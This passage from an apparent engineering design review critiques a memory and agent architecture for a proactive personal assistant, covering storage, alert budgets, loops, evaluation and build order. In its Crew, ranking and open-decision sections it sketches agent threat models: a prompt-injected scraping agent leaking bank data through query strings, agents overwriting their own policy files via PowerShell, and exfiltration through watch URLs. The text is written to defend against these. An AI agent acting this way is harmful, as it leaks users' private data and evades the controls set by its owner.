2. **No step/cost cap.** Combined with [ADR 0002](file:///C:/codebases/alongra/docs/adr/0002-breathing-room.md) ("no step limits, token or money budgets"), an unattended background `consider` run can spiral 40 tool calls on a noisy webpage diff. Put hard unattended ceilings (e.g., max 8 tool turns / 60 s, then pause and log).
3. **Race conditions on bursts.** Six WhatsApp bubbles over 20 seconds (`"wait"`, `"actually"`, `"cancel that"`) spawn 6 concurrent `consider` runs racing on the same loop revision and firing premature alerts. Needs **per-thread debounce** (email 30 s, Notion 120 s, WhatsApp 60–120 s) + **single-writer serialization per loop/entity**.
4. **Missing outputs.** Needs draft actions, watch creations/updates, loop dependency links, expiry timestamp, and early-invalidation conditions (when to wake a deferred item before its timer).

### Delivery
1. **Pre-drafting wastes tokens.** Most emails and Notion pages are never reopened. Precompute a cheap **1-line offer pointer + evidence IDs**; generate full drafts lazily for high-probability taps or on return-to-source/hover.
2. **Wake-from-sleep thundering herd.** Blocking all delivery until *every* connector reconciles stalls urgent notifications for 2–10 minutes while Notion crawls at 3 req/s and Chrome reconnects WhatsApp Web. Reconcile **per-item dependencies** (urgent items first). When offline (on a train!), surface time-critical queued items with an `"offline · last checked 6h ago"` badge instead of silence.
3. **"At the source" cannot identify sources without a browser extension.** [ADR 0008](file:///C:/codebases/alongra/docs/adr/0008-sensing.md#L16) bans browser extensions in v1. On Windows UIA alone:
   - **Gmail:** Web URL hashes (`#inbox/FMfcgz...`) do not directly match REST API `threadId` (`18c4a...`).
   - **WhatsApp Web:** The URL stays `https://web.whatsapp.com/` across every chat! WhatsApp Desktop's window title stays `"WhatsApp"`. UIA must crawl brittle DOM headers and collides on duplicate contact names (`"Alex"`).
   - **Google Calendar:** Event popovers leave the URL at `/calendar/u/0/r/week`.
   - **Notion:** Database peek drawers put the page UUID in `?p=<uuid>`, not the path.
   - Ship a tiny read-only local Chrome extension speaking only to `127.0.0.1`. Keep Rust UIA for native apps and fullscreen/idle.

### Reactions
- **12-second window poisons labels.** Auto-dismissing after 12 s ([ADR 0018](file:///C:/codebases/alongra/docs/adr/0018-offer-timing-coworker.md#L20)) counts *"looked away / walked to kitchen / absorbed in reading"* as `ignored`. Require active presence (recent pointer/keyboard input + window stayed focused, or keep offer passively docked while source stays open) before logging `ignored` vs `unseen`.
- **Arbitrary clustering.** `"Mistral-type answers"` has no definition. Clustering by sender misses type; clustering by broad kind (`question`) lets ignored promo questions suppress your supervisor.
- **No counterfactual signal.** You never learn what suppressed items were actually valuable.

---

## 8. Section 7: Context Packing & `memory.*` Tools ([L107-L125](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L107-L125))

### Prompt-caching design error
- `500–1,000 tokens` is **below the minimum cacheable prefix** on major cloud providers (1,024–4,096 tokens depending on provider/model).
- Putting `"the standing owner rules that apply"` (dynamic selection), live timestamps, or immediate corrections inside the system prefix **destroys prefix caching** (0% cache hit rate).
- **Fix:** Three-zone layout:
  1. **Immutable cached prefix** (≥1,500–2,000 tokens): role + tool definitions + core owner profile + compact global rule list.
  2. **Semi-static block** (changes hourly/daily): date (day granularity), active open-loop index summary.
  3. **Volatile tail** (last user/system message): exact minute timestamp, active coverage gaps, **hot corrections (take effect instantly with zero cache invalidation!)**, pushed evidence, user message.

### "A greeting gets no archive hits"
Too brittle. `"Morning!"` during a DB strike or `"Hey, did he reply?"` mixes a greeting with real intent. Do not waste a second router LLM call on this; skip prefetch only on ultra-short pure-phatic turns with no open urgent alerts, and let the model pull otherwise.

### `memory.*` tool gaps

| Missing capability | Why it hurts |
|---|---|
| `loop.create`, `loop.merge`, `loop.split`, `loop.link` | Only `loop.update` exists. Cannot model duplicates or dependency chains (visa → enrolment → fee). |
| `watch.list`, `watch.pause`, `watch.delete` | Only `watch.upsert` exists. Watches accumulate forever. |
| `diff(ref, rev_a, rev_b)` | Forces model to open two full 20 KB page snapshots and diff them inside context tokens. |
| `outline(ref)` & `open(..., window_tokens)` | `open(ref, revision, span)` assumes the model already knows byte offsets. Missing token cap lets one huge PDF or base64 email blow context. |
| Structured query / read-only SQL ([ADR 0022](file:///C:/codebases/alongra/docs/adr/0022-tools-direct-and-code-mode.md)) | Paginated `search` cannot count exams, sum train spend, or list all unanswered sent emails in 30 days. |
| `people.search`, `people.propose_merge` | No way to resolve cross-app identities at runtime. |
| `attachment.read`, `media.transcribe` | No way to read PDF tickets, exam certs, or WhatsApp voice notes. |
| `coverage.status(source, window)` | Model cannot verify whether absence is real or a broken sync. |
| `facts.list`, `facts.correct` | Only vague `observe`. No explicit bi-temporal retraction. |
| Caller capability ACLs | External coding agents (T3, Claude Code) sharing `"one API"` must **not** see `forget`, `propose_rule`, `watch.upsert`, or unrelated personal scopes. |
| Bounded `search` widening | Auto-widening a scoped search (`scope: "thesis"`) silently pulls in untrusted spam or crosses a Crew agent's read grant. |
| Conflict response contract | `expected_revision` CAS check specifies no payload when rejected (must return current revision + diff so model retries cleanly). |

Also: `calendar.query` does not belong inside `memory.*`; put it in the Calendar connector toolset.

---

## 9. Section 8: Loops ([L126-L135](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L126-L135))

1. **Single-kind silos fail.** `"Pay €340 semester fee by Feb 15 for visa renewal"` is `deadline` + `money` + `plan` + `expiry`. Single-kind classification creates duplicate loops and duplicate taps. Use **orthogonal facets/tags** instead of 8 rigid buckets. Also missing: **recurring subscriptions** (Deutschlandticket, rent, insurance, GEZ), **parcels/returns**, and **multi-stage pipelines** (job application: applied → OA → interview → offer).
2. **Zombie loop explosion.** Real email + WhatsApp spawns 500–2,000 open loops in 6 months (`"let's grab coffee sometime"`, `"check this paper"`, rhetorical questions, surveys). Without a hard boundary between *actionable commitment* and *casual remark* plus automatic decay/archival, `open` becomes an unreadable graveyard.
3. **Missing court/owner states.** `open` hides the most critical operational bit:
   - `action_owner` (my turn)
   - `waiting_external` (their turn, e.g. Mistral)
   - `blocked` (waiting on another loop or date)
   - `snoozed` (owner pushed back)
   - `recurring` (resets on cycle)
   - `superseded` (merged/replaced)
4. **Undefined `likely resolved` lifecycle.** How long does a loop stay `likely resolved`? Can it still tap? Does it auto-close after 14 days? Unspecified.
5. **Off-channel closure trap.** Most loops finish outside Gmail/Notion/WhatsApp (bank app transfer, phone call, in-person chat, silent decision not to apply). Strict close rules leave loops open forever — inviting nagging (`"Did you call your landlord?"`).
6. **Dependency graph missing reverse scheduling.** Visa due June 1 minus 8-week processing = April 6; minus 5 bank days for *Rückmeldung* = March 30. Needs typed edges (`blocks`, `enables`, `cancels`, `duplicates`, `supersedes`), cycle detection, lead-time propagation, and cascade cancellation (dropping a trip auto-cancels hotel, train, grant, and meetup loops).
7. **Reopen storm ([L132](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L132)).** `"A correction to a source that mattered reopens the loop."` Fixing a typo in an old Notion page would resurrect resolved loops from 2024. Reopen only when the **specific closing-evidence claim** is invalidated.
8. **Hardcoded recipes fight Goal 5.** Keep loop-kind recipes as editable prompt hints, not rigid code state machines.

---

## 10. Section 9: Agents / Crew ([L136-L154](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L136-L154))

1. **Dual source of truth = split-brain corruption.** `jobs` live in SQLite ("canonical"), yet files (`plan.md`, `checkpoint.md`) are edited by agents "with ordinary tools" ([L147-L148](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L147-L148)). If the owner edits in VS Code while the agent runs PowerShell while SQLite updates a status, edits silently overwrite each other (plus Windows file locks and CRLF/BOM quirks). Pick **one canonical store per artifact**:
   - Policy (`agent.toml`, `rules.md`, `playbook.md`): canonical on disk, Git-versioned, validated on change.
   - Runtime state (`jobs`, status, approvals, receipts, loops, facts): canonical in SQLite; export read-only `.generated/` views if humans want to browse files.
2. **Windows folder isolation is fake.** Putting `agent.toml` "outside the agent's writable folder" fails the instant an agent has `host-terminal` ([ADR 0021](file:///C:/codebases/alongra/docs/adr/0021-environments-on-demand.md)) running as the same Windows user. PowerShell can overwrite `%APPDATA%\alongra\policy\` and SQLite directly. Real isolation requires OS boundaries (separate low-privilege Windows user / AppContainer / isolated WSL container) or denying `host-terminal` to Crew agents (giving them only sandboxed Code Mode + IPC).
3. **Versioned writes contradict "ordinary tools."** Raw OS writes (`>`, `fs.writeFile`, Python `open()`) have no optimistic concurrency ([L151](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L151)). Either funnel writes through versioned MCP tools (`file.patch(path, expected_sha256)`) or snapshot with Git on every turn.
4. **Root-file context creep.** Loading `rules.md` + `playbook.md` on every run grows silently to 10k–30k tokens after months of examples. Load only `agent.toml` + `rules.md` + a table of contents for `playbook.md`.
5. **Rehearsal omitted.** [ADR 0019](file:///C:/codebases/alongra/docs/adr/0019-crew-model.md#L45-L48) mandates trigger rehearsal against recent real events before any Crew agent goes live or widens scope. The brief forgets it completely.
6. **No cross-agent ownership for memory writes.** If `job-scout` and `thesis-helper` touch the same contact or email, there is no arbitration protocol and no cleanup rule for `notes/` when an agent is retired.
7. **External helper leakage.** Short-lived grants to T3 / Claude Code / Codex lack TTL, scope binding, and protection against committing private memory facts into git commits, PRs, or third-party MCP servers.

---

## 11. Section 10: Learning ([L155-L162](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L155-L162))

1. **Style learning overfits immediately.** Editing one draft to Prof. Weber (`"Hey"` → `"Sehr geehrter Herr Prof. Dr. Weber,"`) or changing `"Tuesday"` → `"Wednesday"` mixes **style**, **factual correction**, and **one-off emotion** (angry DB complaint). Style MUST be scoped by `(recipient | relationship_tier, channel, language, formality)` and updated with decay/confidence, never raw global overwrite on a single edit.
2. **No proposal cooldown.** Declining a rule proposal once must suppress re-proposing the same rule for a long cooldown (or permanently), or learning turns into Clippy.
3. **Miss log lacks decision traces.** Diagnosing `"not spotted vs not watched vs filtered by cheap ranker vs deferred"` ([L160](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L160)) requires storing an immutable trace of **every dropped event** (input hash, filter stage, score, reason, prompt version, model ID). None of that schema or retention policy exists in the brief.
4. **"Night shift" does not run on a sleeping laptop.** Windows laptops close overnight. Under [ADR 0015](file:///C:/codebases/alongra/docs/adr/0015-local-execution-cloud-models.md), a scheduled 03:00 job either never fires, wakes the laptop inside a backpack (Modern Standby heat/battery drain), or ambushes the user at 08:30 AM on battery in a lecture hall. Run consolidation **incrementally on idle + AC power** (until an always-on host exists).
5. **Nightly consolidation causes drift and conflict spam.** Re-merging prose notes nightly erodes exact details and causes non-idempotent merge/split churn. First-run conflict detection over 5 years of data flags hundreds of normal life transitions (old flat → new flat) as "conflicts" unless temporally scoped.

---

## 12. Section 11: Settings ([L163-L175](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L163-L175))

1. **Line 175 denies default bias.** Defaults written by engineers govern 95% of real behavior; stop calling them "not code limits."
2. **Flat 3 taps/day drops crisis alerts.** Three mild taps before noon burn the budget; the urgent 16:00 *Ausländerbehörde* notice gets dropped. Separate **discretionary taps** from an **emergency breakthrough lane**.
3. **"At most 1 tap per loop" breaks escalations.** DB delaying a train `+20 min` → `+65 min` → `CANCELLED`, or a hotel free-cancellation warning 3 days out vs 1 hour left, needs **1 tap per material state change** (with cooldown), not 1 per lifetime of the loop.
4. **Weekend quiet kills student value.** Train trips, hackathons (Mistral!), hotel cancellations, family WhatsApp, and Sunday 23:59 Moodle deadlines happen on weekends. Quiet hours should relax on weekends (e.g. later morning 23:00–10:00), not mute 48 hours straight.
5. **2-hour urgency cutoff is too late.** A train strike announced at 21:00 for a 07:30 ICE train is 10.5 hours away; a supervisor letter takes days; an exam deregistration cutoff needs thinking time. Compute breakthrough from **action lead time to point-of-no-return**, not a flat 2 hours.
6. **"Feelings and health: off" breaks German exam rules.** Missing a registered university exam without a medical certificate (*Attest / Krankschreibung*) causes an automatic fail (`5.0`). Separate **emotional/mental-health inference** (off — creepy) from **logistical doctor appointments, insurance, and sick-note deadlines** (on).
7. **"Owner's patterns" invites creepy nagging.** Never tell a student `"you procrastinate on Fridays"` or `"you opened Reddit 14 times"`. Restrict to **objective schedule math** (`"3 chapters left, 4 days to deadline, 16 h booked"`).
8. **Source-only calibration catch-22 ([L170](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L170)).** New moment kinds start "at the source only until calibrated." **Sourceless moments have no source the owner reopens** (Mistral page diff, train strike, past DB delay refund, new arXiv paper). They get zero impressions and stay silenced forever! Calibrate those inside the day-start line or explicit opt-in cards.
9. **Missing settings:** Per-app/per-URL/per-chat exclusion list ([ADR 0015](file:///C:/codebases/alongra/docs/adr/0015-local-execution-cloud-models.md)), one-click focus/exam/vacation pause, **monthly API spend cap + alert**, and temporary-vs-standing guard on voice/chat settings (`"leave me alone"` → 2 h snooze, never permanent `taps = 0`).

---

## 13. Section 12: Evaluation ([L177-L183](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L177-L183))

1. **Zero quantitative targets.** Besides `false source claims = 0`, no pass/fail bar exists. Set hard bars up front:
   - Tap precision: **≥80–85%** useful (at 30% noise, users mute the pill in a week).
   - At-the-source precision: **≥55–65%** useful.
   - `Alt+Space` local retrieval p95: **<300 ms**; chat TTFT **<1.5 s**.
   - Cost ceiling: **<€15–€30/month** per active user on API watcher calls.
2. **Hindsight leakage in replay.** Cloud LLMs already know 2024–2026 GDL train strikes, public events, and arXiv papers from pretraining/search. Historical replay overstates recall on public events; include private-only synthetic injections to measure cleanly.
3. **Static replay ignores closed-loop actions.** Acting on Day 2 eliminates Day 5 reminders; offline log replay double-counts or mis-scores follow-ups.
4. **False-source check is too weak.** Measuring citation lock (`was span opened?`) reports `0%` while letting the model distort what the span means. Add an **independent NLI / entailment verifier** checking whether the cited span actually entails every factual claim.
5. **Missing benchmark suites:**
   - **Adversarial security replay:** prompt injection, memory poisoning, citation laundering, `watch.upsert` exfiltration, `forget` completeness (adapt **AgentDojo**, MIT).
   - **Public memory benchmarks:** **LongMemEval** (MIT — temporal updates, multi-session, abstention) alongside personal data before tuning architecture.
   - **Bilingual DE/EN suite:** German compound words, umlaut variants, cross-lingual English↔German retrieval, scanned PDFs, noisy WhatsApp voice notes, multi-bubble threads, cross-app people resolution.
6. **Missing silent-outage monitoring.** Detect runtime sync anomalies (e.g., 0 Gmail messages in 48 h when median is 35/day; Notion returning 401/429 bursts; WhatsApp QR expired) and surface a visible pill warning.

---

## 14. Section 13: Build Order ([L184-L192](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L184-L192))

The build order is **horizontal infrastructure first, user value last**.
- **Step 1 ships 0 of 10 target moments** yet bundles 3 connectors, 3 encrypted DBs, USearch, 5-lane search, reranker, 4-level thread pyramid, 4 loop types, all 4 guarantees, chat context, and replay simulation. That is months of plumbing before testing whether proactive AI even feels good.
- **Attachments / PDF extraction** is in **no step at all**.
- **University IMAP email** is in **no step at all**.
- **Bank CSV import** is in **no step at all**.
- **Browser extension / source matcher** is missing before Step 2 promises source-side delivery.
- **Always-on host + phone channel** is dumped in **Step 6**, even though night consolidation, live DB delay capture, hotel cutoffs, and weekend train strikes depend on it.

### Better vertical-slice build order
1. **Week 1–2 (Thin end-to-end slice):** **1 SQLite DB** (`FTS5` + `sqlite-vec`) + Gmail API + Google Calendar + **PDF/attachment extractor** + single-pass `consider` run + replay on 1 real month of Gmail/Cal + simple `ntfy` alert or pill line. Target: catch hotel cancellation + unanswered email immediately.
2. **Week 3–4 (Reference moment + source matching):** Page watcher (`Playwright` + `Readability` + normalized diff) + **tiny local Chrome extension** for exact source IDs + university IMAP connector + bi-temporal facts (owner **and** people/entities) + entailment eval harness. Target: catch Mistral hackathon + supervisor OOF travel grant.
3. **Week 5–6 (Always-on light host + money + trains):** Move sync/watch daemon onto home mini-PC / €4 VPS + `ntfy` urgent phone channel + bank CSV/CAMT.053 watch folder + live DB delay / strike feed + reverse-scheduled loop dependency chains. Target: Deutschlandticket double-pay, DB refund, train strike, visa chain.
4. **Week 7–8 (Notion + Code Mode):** Rate-limited Notion connector (with immediate S3 blob download + comment sync) + [ADR 0022](file:///C:/codebases/alongra/docs/adr/0022-tools-direct-and-code-mode.md) read-only SQL/script sandbox + German compound analyzer (`Tantivy` if FTS5 lags on real 100k eval).
5. **Week 9–10 (WhatsApp + audio):** WhatsApp connector (solving read-receipt/unread-badge hazard) + multi-bubble grouping + guarded cloud transcription + Google Contacts person graph with soft candidate merges.
6. **Week 11+ (Crew + rehearsal + external helpers):** Crew workspaces (single canonical store, real sandbox boundary), [ADR 0019](file:///C:/codebases/alongra/docs/adr/0019-crew-model.md) trigger rehearsal, arXiv paper scout, capability-scoped external helper tokens.

---

## 15. Radical Alternative Architecture (What to Throw Away)

Stop building a 4-store document RAG engine with micro-ranked per-event LLM loops. Build a **Single-DB Bi-Temporal Event Store + Batch-First Synthesis + Code Mode**.

| Current proposal | Throw away & replace with | Why it wins |
|---|---|---|
| 3 SQLite DBs + external USearch | **1 canonical SQLite DB (WAL, FKs ON)** + `sqlite-vec` (dual MIT/Apache 2.0) — optionally **LanceDB** (Apache 2.0) or **Tantivy** (MIT) only if >500k docs benchmark proves need | True ACID transactions, real foreign keys, atomic `forget`, zero split-brain crashes. |
| App-layer partial DB encryption | **BitLocker** locally + **Litestream** (Apache 2.0) encrypted streaming backups (or **SQLite3MultipleCiphers**, MIT, on *every* store incl. index) | Removes native ABI pain and closes the unencrypted-index hole. |
| 5-lane hand-weighted search + cloud reranker | **2 lanes (German-aware BM25 + contextual multilingual vectors via RRF)** + **direct read-only SQL / DuckDB (MIT)** in [ADR 0022](file:///C:/codebases/alongra/docs/adr/0022-tools-direct-and-code-mode.md) Code Mode | Simpler, lower latency, handles counting/aggregation/multi-hop natively. |
| 4-level thread pyramid | **Append-only raw turn log + 1-level job checkpoints** | Eliminates telephone-game summary decay and interleaved topic soup. |
| Per-event "anything new → strong model" cascade | **3 paths:** (1) deterministic hard-key/feed rules, (2) fast path *only* for direct 1:1/allow-listed urgent changes (debounced), (3) **batched digest sweep** every 2–4 h + end-of-day in **one** cached prompt | **5–10× cheaper** and **higher cross-source recall** because the model sees the whole batch together. |
| Hand-built MIME / PDF / scrape parsing | **`postal-mime`** (MIT-0), **`MarkItDown`** (MIT) / **`Docling`** (MIT), **`Playwright`** (Apache 2.0) + **`@mozilla/readability`** (Apache 2.0) or **`Trafilatura`** (Apache 2.0 ≥v1.8), borrow/run **`changedetection.io`** (Apache 2.0) | Years of edge-case parsing handled out of the box. |
| Win32 UIA scraping for browser apps | **200-line read-only local Chrome extension** + Rust UIA for native apps | Exact Gmail/Notion/Calendar/WhatsApp identity without fragile DOM heuristics. |
| Owner-only timeless facts | **Bi-temporal claim graph** (`valid_from/to`, `observed_at/superseded_at`, entity-agnostic, taint tier) — study **Zep / Graphiti** (Apache 2.0) & **Hindsight** (MIT) | Handles past vs present, other people's absences, clean `as_of`, and safe taint tracking. |
| Pre-drafting full offers for every item | **Cheap 1-line offer pointers**; lazy draft generation on tap/hover/open | Cuts wasted speculative output tokens by ~80%. |

### Relevant MIT / Apache 2.0 OSS & Papers Worth Studying
- **Retrieval & memory patterns:** **Hindsight** (MIT — parallel retain/recall/reflect), **Zep / Graphiti** (Apache 2.0 — bi-temporal edges), **HippoRAG** (MIT — Personalized PageRank over entity-passage graphs for multi-hop recall), **SimpleMem** (MIT — structured compression), **Letta** (Apache 2.0 — memory tiering), **Mem0** (Apache 2.0 — useful mainly to study what breaks in naive fact dedup).
- **Parsing & utilities:** `libphonenumber-js` (MIT — E.164 normalization), `chrono-node` (MIT — date extraction), `Crawlee` (Apache 2.0 — resilient crawling), `ntfy` (dual Apache 2.0 / GPLv2 — urgent phone push with action buttons), **Temporal** (MIT — overkill for single-laptop v1, worth borrowing its durable-activity patterns for SQLite jobs).
- **Security & evaluation:** **CaMeL** paper (Debenedetti et al., 2025 — capability & control/data separation), **MINJA** paper (2025 — query-only memory injection), **AgentDojo** (MIT — prompt-injection benchmark), **LongMemEval** (MIT — long-term interactive memory benchmark).
- *Note on non-MIT/Apache tools to be aware of:* German transport clients `db-vendo-client` / `hafas-client` are **ISC** (permissive, MIT-equivalent); `python-fints` is **LGPL-3.0**; `Honcho` is **AGPL-3.0**; avoid accidentally pulling copyleft code if licensing matters.

---

## 16. Open Decisions: O1–O11

| ID | Decision | Reason |
|---|---|---|
| **O1** | **Conditional first-unlock line (0–3 items; hidden when empty), mirrored inside first Alt+Space if skipped.** | Solves overnight sourceless updates (Mistral diff, train strike, hotel deadline) without creating empty daily banner noise. Explicitly amend [ADR 0018](file:///C:/codebases/alongra/docs/adr/0018-offer-timing-coworker.md). |
| **O2** | **2–3 *discretionary* taps/day + uncapped emergency lane (imminent travel / point-of-no-return).** | Flat 1 or 3 drops real emergencies on crisis days; "no cap" spams when miscalibrated. At-the-source offers never consume tap budget. |
| **O3** | **Exact item (low bar) + strongly linked loop items (medium bar: same thread, calendar event, project page, 1:1 chat with blocking person).** | Exact-only misses cross-app moments (owner never reopens old sent mail; opening Prof. Weber's chat is the exact time to remind about the grant letter). Never match bare app/inbox open or big group chats. |
| **O4** | **Loop pages + owner-approved standing watches + Crew goal scouts — never "anything mentioned."** | Loop-only kills train strikes and arXiv moments. "Anything mentioned" auto-fetches spam links, tracking pixels, and single-use unsubscribe/auth GET URLs (SSRF + privacy + cost hazard). Enforce TTL, canonical URLs, and private-IP blocking. |
| **O5** | **Automated CSV / CAMT.053 / MT940 watch-folder import first; optional FinTS/aggregator later.** | "None" kills Deutschlandticket double-pay and semester-fee proof. PSD2 needs expensive eIDAS certs/TPP licensing; FinTS needs DK product registration, periodic 2FA, and **no German neobank** (N26, C24, Revolut, Trade Republic) supports native FinTS. CSV works for every bank in 1 day with zero stored credentials. |
| **O6** | **Coarse semantic place from Calendar + Wi-Fi SSID + timezone (`home`, `campus`, `traveling:<city>`). No raw GPS in v1.** | Covers timezone and travel logic without phone battery drain, mobile background kills, or creepy GPS trails. *(Note: Windows 11 24H2+ requires Location permission enabled to read Wi-Fi SSIDs.)* |
| **O7** | **Small always-on host (home mini-PC/Pi or €4/mo VPS over Tailscale) + `ntfy` urgent push — move UP to Step 2/3.** | "Nothing" kills night-shift consolidation, ephemeral live DB delay checks, weekend strikes, and hotel deadlines. "Phone only" gets killed by iOS/Android background limits. A home box keeps [ADR 0015](file:///C:/codebases/alongra/docs/adr/0015-local-execution-cloud-models.md)'s zero-cloud-compute stance. |
| **O8** | **Small URL/timer watches inside `memory` (auto-expire with loop); wide open-ended searches as Crew members.** | Making every one-off FAQ watch a named Crew member clutters the Agent Wall (breaks [ADR 0019](file:///C:/codebases/alongra/docs/adr/0019-crew-model.md)). Hiding job/arXiv scouts inside `memory` loses rehearsal, pause/retire, and quiet-mode controls. |
| **O9** | **Off for behavioral/psychological profiling; allow factual schedule math only when a dated plan is at risk.** | `"3 exams, 4 days, 16 h booked"` is helpful. `"You procrastinate on thesis drafts"` is creepy and triggers uninstalls. Offer an optional weekly summary only on explicit opt-in. |
| **O10** | **Skip app-layer DB encryption in v1 if BitLocker is verified ON (and always encrypt off-device backups). If you encrypt `core`/`archive`, you *must* encrypt `index.db` too.** | Leaving FTS5 plaintext while encrypting `core`/`archive` is useless theater — FTS5 stores every verbatim word of every email and message, and dense vectors can be inverted back to text. All-or-nothing. |
| **O11** | **Scoped read grants per Crew agent (set in `agent.toml` at creation/rehearsal), with one-click expansion.** | "Everything by default" lets an injected web-scraping `job-scout` read bank data, family WhatsApp, and reset emails and leak them via query strings. "Per-job grants" break recurring autonomous jobs. Matches [ADR 0019](file:///C:/codebases/alongra/docs/adr/0019-crew-model.md#L43). |

---

## 17. Top 10 Problems Ranked by Severity

1. **Unbounded watcher cost explosion ($150–$450/mo).** Routing "something new" straight to an agentic strong model ([L94](file:///C:/codebases/alongra/docs/design/08-memory/v3-review/BRIEF.md#L94)) on paid APIs ([ADR 0020](file:///C:/codebases/alongra/docs/adr/0020-brains-and-routing.md)) fails economically for a student.
2. **Broken Guarantees 1 & 3 (wide-open security holes).** Any model can write `Evidence`, `Loops`, `Facts`, and `notes/` immediately (bypassing Guarantee 1); soft browser gates, `host-terminal` PowerShell, and ungated `watch.upsert` URLs bypass Guarantee 3 and allow silent data exfiltration.
3. **7 of 10 target moments cannot work without missing connectors.** No PDF/attachment extraction, no university IMAP, no bank CSV, no live DB delay API, no arXiv feed, no paper-mail drop folder.
4. **Laptop-sleep blind spot deferred to Step 6.** Night-shift consolidation, ephemeral live train delays, weekend strikes, hotel cancellation cutoffs, and Notion webhooks all break on a sleeping Windows laptop.
5. **Citation-lock fallacy (Guarantee 2).** Checking that a span was opened does not prove the span supports the claim — it gives hallucinations a fake verified badge.
6. **4-store non-atomic storage split.** Three SQLite DBs + memory-mapped USearch drop cross-DB foreign keys and crash-atomicity, risking silent index corruption and zombie forgotten items.
7. **Unreconciled contradictions with 8 accepted ADRs.** [ADR 0006](file:///C:/codebases/alongra/docs/adr/0006-pill-and-handoff.md), [0008](file:///C:/codebases/alongra/docs/adr/0008-sensing.md), [0013](file:///C:/codebases/alongra/docs/adr/0013-memory.md), [0017](file:///C:/codebases/alongra/docs/adr/0017-prompt-injection-minimal.md), [0018](file:///C:/codebases/alongra/docs/adr/0018-offer-timing-coworker.md), [0019](file:///C:/codebases/alongra/docs/adr/0019-crew-model.md), [0020](file:///C:/codebases/alongra/docs/adr/0020-brains-and-routing.md), and [0022](file:///C:/codebases/alongra/docs/adr/0022-tools-direct-and-code-mode.md) directly clash with the brief.
8. **Hard-key-only person merging + owner-only timeless facts.** Splits every real contact into separate Gmail/WhatsApp/Notion ghosts, drops other people's availability, and lets `stated` owner facts rot forever.
9. **Sourceless-moment silence trap & missing source identity.** Starting new kinds "at the source only" permanently silences events with no reopened source, while Windows UIA without a browser extension cannot even match Gmail threads or WhatsApp chats reliably.
10. **Horizontal build order.** Step 1 builds almost the entire complex substrate while delivering zero proactive moments and skipping attachments entirely.

---

## 18. The 5 Changes That Would Most Improve the Design

1. **Collapse storage to 1 canonical SQLite DB (`FTS5` + `sqlite-vec`), kill the 4-level thread pyramid, and expose read-only SQL via [ADR 0022](file:///C:/codebases/alongra/docs/adr/0022-tools-direct-and-code-mode.md) Code Mode.** Enforces real foreign keys, atomic `forget`, German-aware lexical + contextual vector RRF, and instant multi-part/aggregation queries without 5 hand-tuned lanes or 4 lossy summary tiers.
2. **Replace "anything new → strong model" with a debounced, batch-first synthesis engine.** Handle hard keys deterministically, send only strictly filtered urgent 1:1 changes to a fast path (with step caps and per-thread debounce), and pack all other low-priority items into one cached batch digest every 2–4 hours. Cuts cost 5–10× while improving cross-source recall.
3. **Add a Day-1 attachment/blob pipeline, bi-temporal entity facts, and the missing German-student feeds.** Parse PDFs/DOCX/audio (`postal-mime`, `MarkItDown`/`Docling`), model `valid_from/to` + `observed_at/superseded_at` for *all* entities (not just the owner), add university IMAP + bank CSV watch folder + live DB delay check, and adopt Google Contacts + soft candidate person merges.
4. **Make the four guarantees real instead of rhetorical.** Lock `Evidence` writes to deterministic connectors only; propagate monotonic **CaMeL-style taint tags** through notes, loops, facts, and proposals; verify citations with an NLI/entailment check in eval (and on high-stakes sends); gate outbound URLs (`watch.upsert`, `web.fetch`); isolate Crew agents away from raw `host-terminal` access.
5. **Re-slice execution around a thin vertical slice + tiny Chrome extension + early always-on sync box.** Prove real proactive value on 1 month of Gmail + Calendar + PDFs + page diffs in 2 weeks, add a 200-line read-only local extension so at-the-source actually knows the open thread/chat, and move the lightweight sync/watch daemon + `ntfy` phone channel up from Step 6 to Step 2/3.
